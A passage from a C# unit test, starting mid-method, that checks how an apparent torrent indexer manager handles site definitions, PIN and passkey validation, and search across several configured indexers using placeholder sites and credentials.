            Assert.Equal([FieldKind.Secret, FieldKind.Note, FieldKind.Choice, FieldKind.Choice, FieldKind.Switch, FieldKind.Text, FieldKind.Note, FieldKind.Note], by["saltmarsh"].Fields!.Select(f => f.Kind));

            Assert.Equal((true, "You find your PIN on your profile page (saltmarsh.example), below your name."), by["saltmarsh"].Fields![1] is var pin ? (pin.Main, pin.Text!) : default);
            Assert.Equal((true, "Find the Passkey from your account control panel (tinlantern.example)."), by["tinlantern"].Fields![1] is var key ? (key.Main, key.Text!) : default);
            var only = all.Sites.Where(s => s.NameOnly).ToList();
            Assert.Equal([("Velvet Compass", "", null, Lists.NoFile, SiteWay.Nothing), ("Copper Owl", "", null, Lists.ByProgram("Gazelle"), SiteWay.Login)], only.Select(s => (s.Name, s.Address, s.Addresses, s.NotReady!, s.Way)));
            foreach (var s in only) Assert.Equal("site", (await w.Nora.Send("POST", "/api/indexers", Draft(s.Id)).Problem()).Code);

            Assert.True((await w.Add(Draft("dustyharmonica"))).On);
            Assert.Equal("passkey", (await w.Try(Draft("tinlantern", key: "a-good-key", fields: new() { ["passkey"] = "wrong-1" }))).Problem?.Field);
            Assert.True((await w.Add(Draft("tinlantern", key: "a-good-key", fields: new() { ["passkey"] = "9f3" }))).On);
            var no = (await w.Try(Draft("saltmarsh", "https://saltmarsh.example.com", user: "nora_b", password: "the-right-one", fields: new() { ["pin"] = "wrong-1" }))).Problem!;
            Assert.Equal(("pin", "Saltmarsh Lantern refuses this PIN", "Check it on your profile page there."), (no.Field, no.Title, no.Text));
            var x = await w.Add(Draft("saltmarsh", "https://saltmarsh.example.com", user: "nora_b", password: "the-right-one", fields: new() { ["pin"] = "48213", ["sort"] = "seeders", ["freeleech"] = "true" }));
            Assert.Equal(("https://saltmarsh.example.com", "seeders", "true"), (x.Address, x.Fields!["sort"], x.Fields["freeleech"]));
            Assert.Equal(3, (await w.Releases.Search(Want(PastLives))).Offers.Select(o => o.IndexerId).Distinct().Count());
        }
        finally { File.Delete(lines); }
    }
}
